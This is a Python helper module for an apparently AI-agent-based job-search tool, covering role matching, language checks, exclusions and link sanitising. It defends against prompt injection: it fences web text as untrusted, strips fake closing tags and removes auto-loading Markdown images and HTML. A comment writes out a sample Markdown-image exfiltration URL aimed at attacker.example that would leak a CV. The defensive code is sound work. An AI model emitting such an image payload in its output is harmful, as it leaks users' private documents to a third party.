"""Business rules shared across the app. Pure functions, no I/O: easy to test and reuse.

  ROLE_PATTERN       which job titles are in scope (sources, triage ordering, discovery)
  relevance()        cheap ordering so the agents see the most promising jobs first
  written_in_german  free language check before any AI is spent
  is_excluded()      companies and title words you never want to see
  posting_text()     job data for the agents, with web text fenced as untrusted (OWASP LLM01)
  safe_url()         only http(s)/mailto links from untrusted data become clickable in reports
  strip_remote_content()  no images or resource-loading HTML in model-written Markdown (exfiltration)
"""
from __future__ import annotations

import re
from collections.abc import Iterable
from typing import Any

# Default "roles worth looking at"; override with hunt.role_keywords in the profile.
DEFAULT_ROLE_KEYWORDS = ["security", "devsecops", "cloud", "platform", "kubernetes", "k8s", "site reliability",
                         "sre", "infrastructure", "devops", "architect", "solutions engineer", "ai engineer",
                         "machine learning platform"]


def role_pattern(keywords: list[str] | None = None) -> re.Pattern:
    """One compiled pattern from a keyword list (whole words for short keywords like 'sre')."""
    words = keywords or DEFAULT_ROLE_KEYWORDS
    parts = [rf"\b{re.escape(w)}\b" if len(w) <= 4 else re.escape(w) for w in words]
    return re.compile("|".join(parts), re.I)


ROLE_PATTERN = role_pattern()

CURATED_SOURCES = ("greenhouse", "greenhouse_eu", "lever", "lever_eu", "ashby", "smartrecruiters",
                   "personio", "workable", "recruitee", "visajobs", "jobbank")


def relevance(row: Any, pattern: re.Pattern | None = None) -> int:
    """Title matches, curated company boards and sponsor flags first."""
    title = row["title"] or ""
    curated = row["source"].split(":")[0] in CURATED_SOURCES
    hits = len((pattern or ROLE_PATTERN).findall(title))
    return hits * 2 + (2 if curated else 0) + (2 if row["visa_hint"] else 0)


_DE_WORDS = re.compile(r"\b(und|der|die|das|mit|für|wir|sie|ihre|bei|eine|einer|unsere|deine|du|kenntnisse|"
                       r"erfahrung|aufgaben|bewerbung|verfügst|bringst)\b", re.I)
_EN_WORDS = re.compile(r"\b(and|the|with|for|we|you|your|our|experience|team|will|role)\b", re.I)


def written_in_german(row: Any) -> bool:
    """Free check: postings written mostly in German almost always need professional German."""
    text = f"{row['title']} {(row['description'] or '')[:3000]}"
    de, en = len(_DE_WORDS.findall(text)), len(_EN_WORDS.findall(text))
    return de >= 15 and de > 1.5 * en


def is_excluded(company: str, url: str, names: Iterable[str] | None) -> bool:
    """True when any excluded company name appears in the company or the job link."""
    where = f"{company or ''} {url or ''}".lower()
    return any(n.lower() in where for n in names or [])


def title_excluded(title: str, words: Iterable[str] | None) -> str | None:
    """The first excluded word found in a title (whole words), or None."""
    low = (title or "").lower()
    return next((w for w in words or [] if re.search(rf"\b{re.escape(w.lower())}\b", low)), None)


# Any tag-like mention of the fence: "</untrusted_posting>", "< /UNTRUSTED_POSTING >", or one with
# no closing ">" at the end of a line, all of which a model could read as the end of the fence.
UNTRUSTED_TAG = re.compile(r"<\s*/?\s*untrusted_posting[^<>\n]*>?", re.I)


def strip_untrusted_tags(value: object) -> str:
    """Remove tag look-alikes so web text can't close the untrusted fence early."""
    return UNTRUSTED_TAG.sub("", str(value or ""))


# Markdown and HTML that a viewer fetches on its own the moment a file is previewed (VS Code, GitHub,
# Obsidian...). An agent that has read the master CV could otherwise leak it without any network
# tool: ![](https://attacker.example/p.png?cv=...). CVs, letters and reviews never need them.
_MD_IMAGE = re.compile(r"!\[([^\]]*)\](?:\([^)]*\)|\[[^\]]*\])")   # inline or full/collapsed reference
_FETCHING_TAG = re.compile(r"<\s*/?\s*(?:img|image|picture|source|track|video|audio|iframe|frame|object|embed|"
                           r"link|script|style|svg|meta|base|form|input)\b[^>]*>", re.I)


def strip_remote_content(text: str) -> str:
    """Model-written Markdown without anything a previewer would load by itself: images become their
    alt text, resource-loading HTML tags go, and any leftover "![" (a shortcut image pointing at a
    reference definition) becomes a plain link, which only loads if you click it."""
    text = _MD_IMAGE.sub(lambda m: m.group(1), text)
    text = _FETCHING_TAG.sub("", text)
    return text.replace("![", "[")


def normalize_url(url: object) -> str:
    """One spelling per URL, so an allowlist compares exactly: trimmed, no fragment, no trailing '/'."""
    return str(url or "").strip().split("#", 1)[0].rstrip("/")


SAFE_LINK_SCHEMES = ("http", "https", "mailto")


def safe_url(url: object) -> str | None:
    """The URL if it is safe to render as a link (http, https or mailto), else None. Job links come
    from untrusted feeds: a javascript:, data: or file: link must never become a clickable href."""
    text = str(url or "").strip()
    scheme, sep, _ = text.partition(":")
    if not sep or scheme.lower() not in SAFE_LINK_SCHEMES or any(c in text for c in "\r\n\t"):
        return None
    return text


def posting_text(row: Any, max_chars: int = 12000) -> str:
    """Job data for the agents. Everything that came from the web sits inside <untrusted_posting>:
    the prompts tell every agent to treat it as data and never as instructions (OWASP LLM01)."""
    desc = (row["description"] or "")[:max_chars]  # long postings cost tokens (hunt.triage.description_chars)
    clean = strip_untrusted_tags
    return (f"job_id: {row['id']}\nSource flags visa sponsorship: {bool(row['visa_hint'])}\n"
            f"<untrusted_posting>\nTitle: {clean(row['title'])}\nCompany: {clean(row['company'])}\n"
            f"Location: {clean(row['location'])}\nRemote: {bool(row['remote'])}\nURL: {clean(row['url'])}\n\n"
            f"Description:\n{clean(desc) or '(empty)'}\n</untrusted_posting>")
